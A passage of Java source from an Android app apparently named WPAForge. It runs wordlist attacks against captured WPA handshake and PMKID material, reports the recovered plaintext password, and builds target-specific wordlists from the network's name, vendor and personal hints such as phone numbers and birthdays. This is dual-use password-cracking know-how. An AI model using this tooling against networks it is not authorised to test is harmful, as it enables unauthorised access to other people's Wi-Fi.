                    .examine(entries.get(i)).executable) {
                pick = i;
                break;
            }
        }
        if (pick < 0) pick = 0;
        selectMaterialEntry(pick);
        renderAudit();
    }

    /** 从普通文件读材料（仅「扫描 Download」这条尽力而为的路径会用）。 */
    private void runOfflineRead(final java.io.File f) {
        appendLog(L.s("读取材料: ", "Reading: ") + f.getName());
        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.audit.OfflineImport.Result r;
            try {
                r = readOfflineText(new java.io.FileInputStream(f));
            } catch (Throwable t) {
                ui.post(() -> reportOffline(f.getName(), io.github.wlmosv_png.wpaforge.audit
                        .OfflineImport.classifyReadFailure(t), null, t));
                return;
            }
            ui.post(() -> reportOffline(f.getName(), r.status, r, null));
        }, "wpaforge-offline-read").start();
    }

    /** 当前字典的显示名（结果卡用）。 */
    private String dictNameNow() {
        return currentDictName.isEmpty() ? L.s("(未命名)", "(unnamed)") : currentDictName;
    }

    /** 材料类型的人话名。 */
    private String kindOf(io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e) {
        return e == null ? "" : (e.isPmkid() ? "PMKID" : "EAPOL");
    }

    /**
     * 组一条结果（各调用点只关心状态与计数，细节在这里收口）。
     *
     * <p>1.9.44 起把**本次实际使用的字典快照**一并记进结果：名字、来源、内容指纹、
     * 文件路径与文件指纹。没有指纹的话，事后只能看到「07 通用口令榜 · 3336 条」，
     * 无法证明这一次跑的到底是哪一份内容。
     */
    private io.github.wlmosv_png.wpaforge.audit.OfflineVerdict verdictOf(
            io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State st,
            io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e,
            String materialName,
            io.github.wlmosv_png.wpaforge.audit.DictSnapshot snap,
            long tested, long elapsedMs, String hitPassword, String note) {
        io.github.wlmosv_png.wpaforge.audit.DictSnapshot s = snap == null
                ? io.github.wlmosv_png.wpaforge.audit.DictSnapshot.none() : snap;
        return new io.github.wlmosv_png.wpaforge.audit.OfflineVerdict(st,
                materialName == null ? "" : materialName, kindOf(e),
                e == null ? "" : e.ssidLabel(),
                e == null ? "" : io.github.wlmosv_png.wpaforge.audit.Hc22000.hexMac(e.apMac),
                s.empty() ? dictNameNow() : s.name,
                s.empty() ? dictCount() : s.count,
                tested, elapsedMs, System.currentTimeMillis(),
                hitPassword, note,
                s.source, s.fingerprint(), s.filePath, s.fileId());
    }

    /** 已完成候选数占总数的比例；总数未知时给 {@code —}。 */
    private static String pct(long done, long total) {
        if (total <= 0) return "\u2014";
        return String.format(java.util.Locale.ROOT, "%.1f%%", done * 100.0 / total);
    }

    /**
     * 对一条材料跑当前字典 —— **先把字典冻结成快照**，再交给引擎。
     *
     * <h3>为什么必须冻结</h3>
     * 以前这里直接抓 {@code currentDict} 这个字段，而它不是原子的：
     * 派生字典是后台线程里算完由 {@code ui.post} 换上去的，落盘失败时路径还是空的。
     * 于是存在「界面已经显示字典 B、本次任务还在跑字典 A」的窗口。
     * 现在改走 {@link io.github.wlmosv_png.wpaforge.audit.AuditWorkflow#beginRun()}：
     * 拿到的是一份**不可变副本** + 与界面显示完全一致的内容指纹，
     * 之后再怎么换字典都动不了这一跑。
     *
     * <p>三段分流，<b>绝不混为一谈</b>：
     * <ol>
     *   <li>材料本身不完整 → 直接拒绝执行，结果为 BAD_MATERIAL；</li>
     *   <li>用户停止 → CANCELLED（不是未命中）；</li>
     *   <li>跑满字典没找到 → MISS（这才是未命中）。</li>
     * </ol>
     */
    private void runOfflineOne(final io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e) {
        if (offlineBusy) {
            Toast.makeText(this, L.s("正在比对，等这一轮结束", "Already running"),
                    Toast.LENGTH_SHORT).show();
            return;
        }

        // ---- 1) 材料诊断（与步骤 ② 同一份判据） ----
        final io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report rep =
                io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.examine(e);
        lastEntry = e;
        lastReport = rep;
        if (!rep.executable) {
            workbench.selectEntry(workbench.selectedIndex(), false, rep.whyNot());
            auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL, e.label(),
                    L.s("材料异常，未执行: ", "Material problem, not executed: ") + rep.whyNot(),
                    rep.allIssues());
            setVerdict(verdictOf(
                    io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.BAD_MATERIAL,
                    e, workbench.materialName(), workbench.dictionary(), 0, 0, "", rep.whyNot()));
            renderAudit();
            return;
        }

        // ---- 2) 冻结本次任务（字典只在这里取一次） ----
        final io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Frozen frozen =
                workbench.beginRun();
        if (frozen == null) {
            String why = workbench.blocker();
            Toast.makeText(this, why.isEmpty()
                            ? L.s("当前无法开始", "Cannot start now") : why,
                    Toast.LENGTH_LONG).show();
            renderAudit();
            return;
        }
        final io.github.wlmosv_png.wpaforge.audit.DictSnapshot snap = frozen.snap;
        // 进程级独占：Activity 被回收后重建的新实例也能看见"上一个实例还在跑"。
        final String runToken = "offline|" + workbench.materialName() + "|"
                + snap.fingerprint() + "|" + System.currentTimeMillis();
        if (!io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.tryAcquire(runToken)) {
            workbench.endRun();
            Toast.makeText(this, L.s("进程内已有一次比对在进行（可能来自上一次会话），先等它结束。",
                    "A comparison is already running in this process (possibly from a previous "
                            + "session) - wait for it."), Toast.LENGTH_LONG).show();
            renderRunCard();
            return;
        }
        // 材料名在这一刻固定：结果卡的材料身份不能再读可变字段，
        // 否则「跑的过程中换材料」会把结果记到另一个文件名上。
        final String matName = workbench.materialName();
        frozenMaterialName = matName;
        io.github.wlmosv_png.wpaforge.OfflineRunStore.saveInflight(this,
                new io.github.wlmosv_png.wpaforge.audit.InflightRun(
                        matName, snap.name, snap.fingerprint(), System.currentTimeMillis()));
        renderInflight();
        final long t0 = System.currentTimeMillis();
        final long total = frozen.candidateCount();
        final long step = Math.max(1L, total / 100L);

        offlineBusy = true;
        offlineLastTested = 0L;
        stopStallWatchdog();
        final io.github.wlmosv_png.wpaforge.audit.AuditEngine engine =
                new io.github.wlmosv_png.wpaforge.audit.AuditEngine();
        runningEngine = engine;
        renderRunCard();
        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO, e.label(),
                L.s("开始比对：", "Comparing: ") + snap.count + L.s(" 条候选", " candidates"),
                L.f("材料: %s\n目标 SSID: %s\n材料类型: %s\n字典: %s\n候选数: %d"
                                + "\n内容指纹: %s\n文件指纹: %s",
                        "Material: %s\nTarget SSID: %s\nType: %s\nDictionary: %s\n"
                                + "Candidates: %d\nContent id: %s\nFile id: %s",
                        e.label(), e.ssid == null ? "" : e.ssid, kindOf(e), snap.name,
                        snap.count, snap.fingerprint(),
                        snap.fileId().isEmpty() ? L.s("未落盘", "not on disk") : snap.fileId()));

        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.audit.AuditEngine.Result[] out = {null};
            final String[] err = {null};
            io.github.wlmosv_png.wpaforge.audit.AuditEngine.Progress cb =
                    new io.github.wlmosv_png.wpaforge.audit.AuditEngine.Progress() {
                @Override public void onProgress(long tested, long t, String found) {
                    // 每 ~1% 更新界面进度；每 ~10% 才写一条记录，避免把记录刷爆。
                    if (tested % step != 0) return;
                    final long tt = tested, nn = t;
                    final long el = System.currentTimeMillis() - t0;
                    ui.post(() -> {
                        offlineLastTested = tt;
                        updateLiveProgress(tt, nn, el);
                        if (tt % (step * 10L) == 0) {
                            auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.PROGRESS,
                                    "",
                                    tt + " / " + nn + "  (" + pct(tt, nn) + ")",
                                    L.f("已处理 %d / %d 条（%s），耗时 %s",
                                            "Processed %d / %d (%s), elapsed %s",
                                            tt, nn, pct(tt, nn), fmtDuration(el)));
                        }
                    });
                }
                @Override public void onDone(io.github.wlmosv_png.wpaforge.audit.AuditEngine.Result r) {
                    out[0] = r;
                }
                @Override public void onError(String message) {
                    err[0] = message;
                }
            };
            try {
                // 走冻结包 —— 「界面显示什么字典，这一跑就用什么字典」在结构上成立。
                frozen.run(engine, e, cb);
            } catch (Throwable t) {
                err[0] = String.valueOf(t);
            }

            final long ms = System.currentTimeMillis() - t0;
            final io.github.wlmosv_png.wpaforge.audit.AuditEngine.Result r = out[0];
            final String e0 = err[0];
            ui.post(() -> {
                try {
                    if (e0 != null || r == null) {
                        String why = e0 == null
                                ? L.s("引擎没有返回结果", "engine returned nothing") : e0;
                        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL,
                                snap.name, L.s("执行失败: ", "Failed: ") + why, why);
                        setVerdict(verdictOf(
                                io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.FAILED,
                                e, frozenMaterialName, snap, r == null ? 0 : r.tested, ms,
                                "", why));
                    } else if (r.cancelled) {
                        // 取消不是未命中 —— 单独一条状态，别糊在一起。
                        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.CANCEL,
                                snap.name,
                                L.s("已取消：跑到 ", "Cancelled at ") + r.tested + " / " + snap.count
                                        + L.s(" 条（不能算未命中）", " (this is not a miss)"),
                                L.f("已处理 %d / %d 条（%s），耗时 %s",
                                        "Processed %d / %d (%s), elapsed %s",
                                        r.tested, snap.count, pct(r.tested, snap.count),
                                        fmtDuration(ms)));
                        setVerdict(verdictOf(
                                io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.CANCELLED,
                                e, frozenMaterialName, snap, r.tested, ms, "",
                                L.s("用户停止", "stopped by user")));
                    } else if (r.hit) {
                        // 日志里**绝不出现明文口令**：只记位次与耗时。
                        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK,
                                snap.name,
                                L.s("命中（字典第 ", "HIT (rank ") + r.hitIndex
                                        + L.s(" 位，耗时 ", "), took ") + ms + " ms）",
                                L.f("字典: %s（内容指纹 %s）\n位次: %d / %d\n耗时: %s\n"
                                                + "口令明文不写入任何日志，只看结果卡。",
                                        "Dictionary: %s (content id %s)\nRank: %d / %d\n"
                                                + "Elapsed: %s\nThe plaintext password is never "
                                                + "written to any log - read it on the result card.",
                                        snap.name, snap.fingerprint(), r.hitIndex, snap.count,
                                        fmtDuration(ms)));
                        setVerdict(verdictOf(
                                io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.HIT,
                                e, frozenMaterialName, snap, r.tested, ms, r.hitPassword, ""));
                    } else {
                        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN,
                                snap.name,
                                L.s("未命中：跑完 ", "No hit: exhausted ") + r.tested
                                        + L.s(" 条，耗时 ", " entries in ") + ms + " ms",
                                L.f("字典: %s（内容指纹 %s）\n已跑完 %d / %d 条\n耗时: %s\n"
                                                + "这只说明本次材料与这本字典的候选集合没有匹配，"
                                                + "不代表目标密码不存在于其他字典。",
                                        "Dictionary: %s (content id %s)\nExhausted %d / %d\n"
                                                + "Elapsed: %s\nThis only means this material and "
                                                + "this candidate set found no match - the password "
                                                + "may well exist in another dictionary.",
                                        snap.name, snap.fingerprint(), r.tested, snap.count,
                                        fmtDuration(ms)));
                        setVerdict(verdictOf(
                                io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.MISS,
                                e, frozenMaterialName, snap, r.tested, ms, "", ""));
                    }
                } finally {
                    offlineBusy = false;
                    runningEngine = null;
                    workbench.endRun();
                    io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.release(runToken);
                    io.github.wlmosv_png.wpaforge.OfflineRunStore.clearInflight(this);
                    stopStallWatchdog();
                    renderAudit();
                    renderOfflineVerdict();
                }
            });
        }, "wpaforge-offline-run").start();
    }

    /** 运行中刷新进度条（不重建整张卡）。 */
    private void updateLiveProgress(long tested, long total, long elapsedMs) {
        if (auditProgress == null) return;
        float p = total > 0 ? (float) ((double) tested / (double) total) : 0f;
        auditProgress.setProgress(p);
        auditProgress.setText(tested + " / " + total + L.s(" 条", " entries"),
                String.format(java.util.Locale.ROOT, "%.1f%%", p * 100f));
        String rate = elapsedMs > 0
                ? String.format(java.util.Locale.ROOT, "%.0f", tested * 1000.0 / elapsedMs)
                  + L.s(" 条/秒", "/s")
                : "";
        auditProgress.setSubText(L.s("已用 ", "elapsed ") + fmtDuration(elapsedMs)
                + (rate.isEmpty() ? "" : "  \u00b7  " + rate));
        auditProgress.requestLayout();
    }


    /**
     * 回到前台时检查：后台期间引擎是不是被系统挂起过。
     *
     * <p>判据：任务在跑，但最近一次心跳距今超过 90 秒 —— 说明中间一段时间
     * 引擎完全没推进。实测（ColorOS 15）后台会限制应用，表现为 su 命令卡住、
     * 引擎线程阻塞在管道读上，界面上看起来像「任务停了，回到应用才继续」。
     */
    private void checkBackgroundStall() {
        try {
            CrackService svc = liveService();
            if (svc == null || !svc.isWorking()) return;
            long last = Prefs.lastBeat(this);
            if (last <= 0) return;
            long gap = System.currentTimeMillis() - last;
            if (gap > 90_000L) {
                appendStreamColored(L.s(
                        "检测到后台期间任务被系统挂起过（约 " + (gap / 1000) + " 秒没有推进）。"
                        + "若反复出现，请到设置页看「保活状态」。",
                        "Background stall detected (~" + (gap / 1000) + "s without progress). "
                        + "See \"Keep-alive status\" in Settings if it repeats."), DANGER);
            }
        } catch (Throwable ignored) {}
    }

    /** 刷新「保活状态」卡片 */
    private void refreshKeepAlive() {
        if (keepAliveLabel == null) return;
        boolean batteryOk = false;
        try {
            android.os.PowerManager pm = (android.os.PowerManager)
                    getSystemService(android.content.Context.POWER_SERVICE);
            if (pm != null) batteryOk = pm.isIgnoringBatteryOptimizations(getPackageName());
        } catch (Throwable ignored) {}
        StringBuilder sb = new StringBuilder();
        sb.append(batteryOk ? "✓" : "✗")
                .append(L.s(" 电池优化豁免（关屏后不被限制）\n",
                        " battery-optimisation exemption (no throttling with screen off)\n"));
        sb.append(CrackService.isRunning() ? "✓" : "·")
                .append(L.s(" 前台服务（任务运行时自动开启）\n",
                        " foreground service (starts with the task)\n"));
        sb.append("·").append(L.s(" 系统深度睡眠白名单：任务启动时自动写入（需要 root）",
                " OS deep-sleep whitelist: written automatically at task start (needs root)"));
        keepAliveLabel.setText(sb.toString());
    }

    private void updateDictStatus() {
        if (dictStatus == null) return;
        /* 终态计划的提示尾巴（1.9.111）。
         *
         * 计划结束后**不再占据**这一行：它已经不能执行，写「多字典计划: 已结束」
         * 会让用户以为还处在计划模式（随之点字典进管理页，正是 2026-12-20 的事故）。
         * 现在这里正常显示**单字典状态**，只在末尾挂一句提示，
         * 提示本身可以点开去看/清理（dictStatus 的条件点击）。
         *
         * 注意：只有「曾经启用过计划」才挂这句 —— 也不看 usePlanMode，
         * 因为进程重启后它是 false，但盘上那份终态计划确实还在，用户要能找到它。 */
        final io.github.wlmosv_png.wpaforge.audit.DictPlan stalePlan = planOnDisk();
        /* 提示只陈述事实，不再写「点此行处理」—— 那会引导用户点到计划管理里去，
         * 而他此刻想看的是字典。入口在字典页底部，那里有明确的名字。 */
        /* 行首那个全角空格是历史排版 hack（当年这一行跟上一段挤在同一行）。
         * 现在它前面可能还有 switchHint，拼出来就是「…不用先停止　\n上一份…」——
         * 行尾挂一个看不见的空格。去掉。 */
        final String staleNote = (stalePlan != null && stalePlan.state.isTerminal())
                ? L.s("\n上一份多字典计划已结束（" + stalePlan.items.size()
                                + " 本 · " + io.github.wlmosv_png.wpaforge.audit.DictPlan
                                .stateLabel(stalePlan.state) + "）",
                        "\nprevious multi-dictionary plan finished ("
                                + stalePlan.items.size() + " dicts)")
                : "";

        /* 「换跑法不用先停止」这句必须覆盖**两种**暂停态（1.9.114）。
         *
         * 第一版只加在单字典分支里，而计划暂停时走的是上面的计划分支 ——
         * 恰恰是用户报的那个场景（多字典计划跑了一会暂停），提示没出现。
         * 真机截图抓到的就是这一条。 */
        final TaskQueue.Task liveNow = liveQueueTask();
        final String switchHint = (liveNow != null
                && liveNow.state == io.github.wlmosv_png.wpaforge.audit.TaskQueue.State.PAUSED)
                ? L.s("\n想换跑法？直接点上面那行字典，不用先停止",
                      "\nSwitch anytime \u2014 tap the dictionary line above, no Stop needed")
                : "";

        if (RUN_PLAN.equals(runningMode())) {
            io.github.wlmosv_png.wpaforge.audit.DictPlan lp = livePlan();
            if (lp != null && !lp.items.isEmpty()) {
                if (lp.state.isTerminal()) {
                    /* 不再 return —— 落到下面的单字典分支，末尾统一挂 staleNote。 */
                } else {
                    /* 1.9.100：这两行必须**互补**，不能各说一遍同一件事。
                     *
                     * 上一行已写「多字典计划 · N 本 · 当前「名称」」，
                     * 运行中的计划行（planLineView）写「第 K/N 本 · 完成 · 跳过 · 剩余 · %」。
                     * 所以这里只补充**执行策略**：会不会自动接力、还剩几本、命中即停。
                     * 早先版本在这里也写「N 本 · 当前第 K 本」，真机同屏出现两遍。 */
                    io.github.wlmosv_png.wpaforge.audit.DictPlan.Progress pg = lp.snapshot();
                    final int left = pg.waiting + pg.running;
                    dictStatus.setText(L.s(
                            (lp.autoAdvance ? "自动连跑" : "单本停")
                                    + " · 剩余 " + left + " 本未跑 · 命中即停",
                            (lp.autoAdvance ? "auto-advance" : "stop each")
                                    + " · " + left + " left · stops on hit")
                            + switchHint);
                    dictStatus.setMaxLines(switchHint.isEmpty() ? 2 : 3);
                    /* 运行中才在这里收工；终态继续往下走单字典分支。 */
                    return;
                }
            }
        }
        /* 1.9.99：有活动任务时，第二行必须说**任务用的那本**字典。
         *
         * 旧实现只看 currentDictSource（用户手选的来源），于是计划任务在服务
         * 未起来时显示成「当前字典: 未选择 · 4800 条」——
         * 同一张卡第一行明明写着「已暂停 · 06 通用密码数据集 11/4800」。
         * 两行自相矛盾，用户不知道到底哪句是真的。
         */
        TaskQueue.Task liveT = liveQueueTask();
        if (liveT != null && liveT.dictName != null && !liveT.dictName.isEmpty()) {
            int total = liveT.dictSize > 0 ? liveT.dictSize : liveT.completedCount();
            /* switchHint 在方法开头按「本目标是否有 PAUSED 任务」算好了，
             * 两种跑法共用一份 —— 同一句话只写一次，不各写一版。 */
            /* 1.9.100：上一行（connectDictView）已经写了「已暂停 · 名称 12/2493」，
             * 这里再写一遍名字与进度纯属重复。改成**补充信息**：
             * 来源 + 剩余条数 + 会被自动跳过的条数。 */
            final int remain = Math.max(0, total - liveT.completedCount());
            final StringBuilder sb = new StringBuilder();
            if (liveT.fromPlan) {
                sb.append(L.s("计划任务", "plan task"));
            } else if (currentDictSource != null && !currentDictSource.isEmpty()) {
                sb.append(L.s("来源 ", "source ")).append(sourceLabel(currentDictSource));
            }
            if (total > 0) {
                if (sb.length() > 0) sb.append(" · ");
                sb.append(L.s("剩余 " + remain + " 条", remain + " left"));
            }
            /* 这里**不能**再拼「其中 N 条将跳过」：那个 N 属于**当前选中的字典**，
             * 而这一行说的是**任务**那本字典（1.9.100 真机：换了通用表之后，
             * 这一行变成「计划任务 · 剩余 2474 条 · 其中 1 条跑过将跳过」——
             * 2474 来自旧字典、1 来自新字典，两个字典的数字混在一句话里）。 */
            dictStatus.setText(sb.toString() + switchHint + staleNote);
            /* 这行现在可能有三段（补充信息 / 换跑法提示 / 旧计划提示），放开到 3 行，
             * 否则最后一段会被 END 省略号吃掉。 */
            dictStatus.setMaxLines(switchHint.isEmpty() ? 2 : 3);
            return;
        }
        int n = dictCount();
        if (n == 0) {
            /* 没有字典时上面那行已经写着「未选择字典 —— 点这里选择」，
             * 这里再说一遍「当前字典: 未选择」就是同一句话的两种措辞。
             * 只留计划提示（如果有）。 */
            dictStatus.setText(staleNote);
            return;
        }
        /* 这一行**不重复字典名**（1.9.112）。
         *
         * 成因与 sourceLabel(SRC_GENERIC) 是同一个病：上面 connectDictView 已经
         * 写着「123 条 · 内置生成器」，这里又写「当前字典: 通用弱口令表 · 123 条」——
         * 一句话说两遍还算小事，要命的是**两处的名字取自不同字段**
         * （currentDictName vs sourceLabel(currentDictSource)）。字段一漂移，
         * 同一本字典就在同一张卡上有了两个名字，用户只能理解成两本。
         *
         * 现在这行只说上一行**没有的**信息：预计耗时 + 会被跳过的条数。
         * 想换名字，去改 connectDictView 那一处即可。 */
        String skip = (currentDictSkipped > 0)
                ? L.s(" · 其中 " + currentDictSkipped + " 条本目标跑过，将自动跳过",
                      " \u00b7 " + currentDictSkipped + " already tried here \u2014 will be skipped")
                : "";
        dictStatus.setText(L.s("约 ", "~") + Prefs.estimate(this, n) + skip + staleNote);
    }

    /**
     * 破解页的「字典来源」。四个来源做成一屏**可点卡片**。
     *
     * 用户原话：「那个选择字典文件，不知道的人还以为不是个选项呢」。
     * 所以这一屏要同时回答三件事：
     *   ① 这行能不能点 —— 每行右侧自绘 `›`，不是纯文字
     *   ② 现在用的是哪个 —— 选中行换琥珀底 + 琥珀 `✓` + 琥珀标题，
     *      外加顶部一行「当前: …」
     *   ③ 点了会发生什么 —— 副标题给**真实条数与预计耗时**
     *      （三种方式的代价差一个数量级：几十条 vs 三百多条，以前一个字都没提）
     *      2026-12-03：条数与耗时改为**动态取** genericDictSize() + RateModel，
     *      不再硬编码「一千七百多条 / 一个多小时」（实际 336 条 ≈ 34 分钟）。
     *
     * 图标全部来自 {@link DictIcons}，Canvas 自绘，不依赖 emoji 字体。
     */
    private void showDictSource() {
        final io.github.wlmosv_png.wpaforge.audit.ProfileStore.Pick pick = profileForCurrentTarget();
        final io.github.wlmosv_png.wpaforge.audit.SeedModel cur = pick.seeds;
        final int budget = Prefs.deriveBudget(this);
        final io.github.wlmosv_png.wpaforge.audit.TriedSet tried = triedForCurrentTarget();

        // 画像能出多少条：拿真实实现算一次（几毫秒），没有目标就用占位目标
        int seedCount = 0;
        try {
            io.github.wlmosv_png.wpaforge.core.NetRecord t = targetNet != null
                    ? targetNet
                    : new io.github.wlmosv_png.wpaforge.core.NetRecord("sample",
                            "00:00:00:00:00:00", -60, 2432,
                            io.github.wlmosv_png.wpaforge.core.NetRecord.Security.WPA2, false, "");
            /* 预览必须与执行**同源**（2026-12-05，P0-A1）。
             *
             * 旧实现硬编码 vendorName=null，而真实派生传 OuiLookup.vendor() ——
             * 实测面板显示 70 条、实际派生 82 条（少算 12 条厂商词元）。
             * 现在传真实厂商，两处调同一个 build()、同一组参数。
             *
             * t 也可能是占位目标（未选目标时）—— 那时 vendor 为 null 是正确的，
             * 因为占位 BSSID 00:00:00:00:00:00 本来查不到厂商。 */
            final String vendor = targetNet != null
                    ? io.github.wlmosv_png.wpaforge.scan.OuiLookup.vendor(this, targetNet.bssid)
                    : null;
            seedCount = io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.build(
                    t, budget, vendor, cur,
                    io.github.wlmosv_png.wpaforge.audit.CnHot.load(this)).candidates.size();
        } catch (Throwable ignored) {}
        final int generic = genericDictSize();

        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("用什么密码字典", "Which password source"),
                        L.s("先填线索最划算：实测命中有一半发生在第 1 条。",
                                "Fill hints first \u2014 half of the real hits landed on candidate #1."));
        /* 1.9.100：「当前: 未选择 · 2493 条」是自相矛盾的。
         *
         * 真机：单字典模式、任务已暂停（有 2493 条候选、来自 01 内置弱口令常用），
         * 而 currentDictSource 为空 → 标签回落成「未选择」，条数却是真实 2493。
         * 用户读到的意思是「没选，但有两千多条」。
         *
         * 现在：有活动任务时直接用**任务那本**的名字；没有才说「未选择」，
         * 且「未选择」不跟条数拼在一起。 */
        /* 顶部状态行必须**跟着跑**（1.9.112）。
         *
         * 用户原话：「跑字典的时候既然字典选择页面显示剩余多少，就应该同步状态，
         *   下面已经在跑 上面没变化也不行」。
         *
         * 旧实现是一次性 d.addHint(字符串)：打开弹窗时算一遍就冻住了。
         * 之后任务推进、接力切到下一本、甚至跑完停止，这一行都不再变。
         *
         * 现在：自持 TextView + 1 秒心跳，数据源与破解页完全同源
         * （见 dictSourceHeaderText），不另算速率/ETA，不造第二口径。
         * 心跳靠 raw().isShowing() 自杀，弹窗一关就不再跑。 */
        final int triedForHeader = tried.size();
        final TextView srcHeader = new TextView(this);
        srcHeader.setTextSize(AmberTheme.FS_SMALL);
        srcHeader.setTextColor(TEXT_DIM);
        srcHeader.setLineSpacing(px(4), 1f);
        srcHeader.setText(dictSourceHeaderText(triedForHeader));
        d.addView(srcHeader);
        final Runnable srcHeaderTick = new Runnable() {
            @Override public void run() {
                if (!d.raw().isShowing()) return;
                srcHeader.setText(dictSourceHeaderText(triedForHeader));
                ui.postDelayed(this, 1000);
            }
        };
        ui.postDelayed(srcHeaderTick, 1000);

        /* 1.9.113：多字典计划启用时，单字典这四行**都不勾**。
         *
         * 真机截图：启用计划后「按目标派生」与「多字典计划」两行同时高亮 + 双勾 ——
         * 因为前者的判据只看 currentDictSource，后者看 planModeActive()，
         * 两个维度混在同一组单选里。用户的读法是「两本一起跑」，
         * 而实际只会按计划跑。
         *
         * 执行方式只有一个，勾也只能有一个。 */
        final boolean planOn = planModeActive();

        d.addIconItem(DictIcons.Kind.PROFILE,
                L.s("已知密码线索", "Known hints"),
                (cur.isEmpty()
                        ? L.s("还没填。手机号 / 生日 / 姓名拼音 / 门牌 —— 最值钱的一步",
                                "Not filled. Phone / birthday / pinyin / floor \u2014 best payoff")
                        : L.f("已填 %d 项 · 可出 %d 条", "%d filled \u00b7 %d candidates",
                                cur.count(), seedCount))
                        ,
                false,
                dd -> showSeedDialog());

        d.addIconItem(DictIcons.Kind.TARGET,
                L.s("按目标派生（推荐）", "Derive from target (recommended)"),
                (targetNet == null
                        ? L.s("先选一个目标网络", "Pick a target network first")
                        : (cur.isEmpty()
                                ? L.s("还没填线索，只会出通用词表",
                                        "No hints \u2014 generic list only")
                                : L.s("线索 + 通用弱口令现场生成",
                                        "Hints + common weak lists, built on the fly"))
                                + " · " + seedCount + L.s(" 条 · 约 ", " entries \u00b7 ~")
                                + Prefs.estimate(this, seedCount)),
                !planOn && SRC_PROFILE.equals(currentDictSource),
                dd -> deriveFromTarget());

        d.addIconItem(DictIcons.Kind.FILE,
                L.s("用自己的字典文件", "Use your own wordlist"),
                L.s("从手机里挑一份现成的词表", "Pick an existing wordlist from the phone")
                        + (tried.size() > 0
                                ? L.s(" · 跑过的会自动跳过", " \u00b7 already-tried skipped") : ""),
                !planOn && SRC_FILE.equals(currentDictSource),
                dd -> showDictPicker());

        /* 标题取 DerivedDicts.generatorName()，与顶部「当前:」和磁盘文件名同源。
         * 写死「通用弱口令表」就是上面那段注释说的第二名字。 */
        d.addIconItem(DictIcons.Kind.GENERIC,
                io.github.wlmosv_png.wpaforge.audit.DerivedDicts.generatorName(),
                L.s("不看目标", "Target-agnostic") + " · " + generic + L.s(" 条 · 约 ", " entries \u00b7 ~")
                        + Prefs.estimate(this, generic),
                !planOn && SRC_GENERIC.equals(currentDictSource),
                dd -> buildGenericDict());

        /* ── 多字典计划：这是**唯一**的计划入口（1.9.112 / 1.9.113）──
         *
         * 四态，一个都不能少。上一版只有三态，把「已建好但没启用」并进了
         * else 分支，于是出现两处谎报（2026-12-20 真机复现）：
         *   · 一份 IDLE（还没开始）的计划，副标题写着「在跑：第 1/2 本」；
         *   · 而它其实没被启用 —— 选中态按 planModeActive() 算，所以不亮。
         * 用户看到的就是「选了好多字典，返回一看没有选中状态」。
         *
         *   ① 没建过                    → 引导去建（picker）；
         *   ② 已建但已结束（终态）        → 明说「已结束」，进去看/清理/重置；
         *   ③ 已建、未终结、**没启用**    → 明说「还没启用」，点进去启用；
         *   ④ 已启用（planModeActive）   → 显示真实进度。
         *
         * 选中态只看 planModeActive()：终态与未启用都不算"正在用"。
         */
        {
            io.github.wlmosv_png.wpaforge.audit.DictPlan plan =
                    io.github.wlmosv_png.wpaforge.audit.DictPlan.load(
                            io.github.wlmosv_png.wpaforge.audit.DictPlan.fileFor(this, currentTargetKey()));
            final boolean built = plan != null && !plan.items.isEmpty();
            final boolean finished = built && plan.state.isTerminal();
            final boolean active = planModeActive();

            String planSub;
            if (!built) {
                planSub = L.s("还没建。把几本字典排成一个顺序，跑完一本自动接下一本",
                        "Not built. Order several dictionaries; each one hands off to the next");
            } else if (finished) {
                planSub = L.f("已结束（%d 本 · %s）· 点进去可查看/清理/重置",
                        "Finished (%d dictionaries · %s) · tap to view/clear/reset",
                        plan.items.size(),
                        io.github.wlmosv_png.wpaforge.audit.DictPlan.stateLabel(plan.state));
            } else if (!active) {
                /* ③ 已建好、能跑、但当前执行方式仍是单字典。
                 * 这一态以前并进 ④，写成「在跑」—— 用户读到的意思是
                 * 「已经在按这个顺序跑了」，可实际跑的是另一本。 */
                planSub = L.f("已建好 %d 本 · 还没启用 · 点进去就能启用或调顺序",
                        "%d dictionaries ready · not enabled · tap to enable or reorder",
                        plan.items.size());
            } else {
                io.github.wlmosv_png.wpaforge.audit.DictPlan.Progress pg = plan.snapshot();
                final int left = pg.waiting + pg.running;
                if (plan.state == io.github.wlmosv_png.wpaforge.audit.DictPlan.State.RUNNING) {
                    planSub = L.f("在跑：第 %d/%d 本 · 完成 %d · 剩余 %d 本 · %s",
                            "Running: #%d/%d · done %d · %d left · %s",
                            plan.displayIndex(), plan.items.size(), pg.done, left,
                            plan.autoAdvance ? L.s("自动连跑", "auto-advance")
                                    : L.s("单本停", "stop each"));
                } else if (plan.state == io.github.wlmosv_png.wpaforge.audit.DictPlan.State.PAUSED) {
                    planSub = L.f("已暂停：第 %d/%d 本 · 完成 %d · 剩余 %d 本",
                            "Paused: #%d/%d · done %d · %d left",
                            plan.displayIndex(), plan.items.size(), pg.done, left);
                } else {
                    /* 已启用但还没点开始（IDLE / BLOCKED / ERROR 都落这里）——
                     * 状态是真话，别夸大成「在跑」。
                     *
                     * IDLE 时 stateLabel 也是「未开始」，和前面那句重复（真机
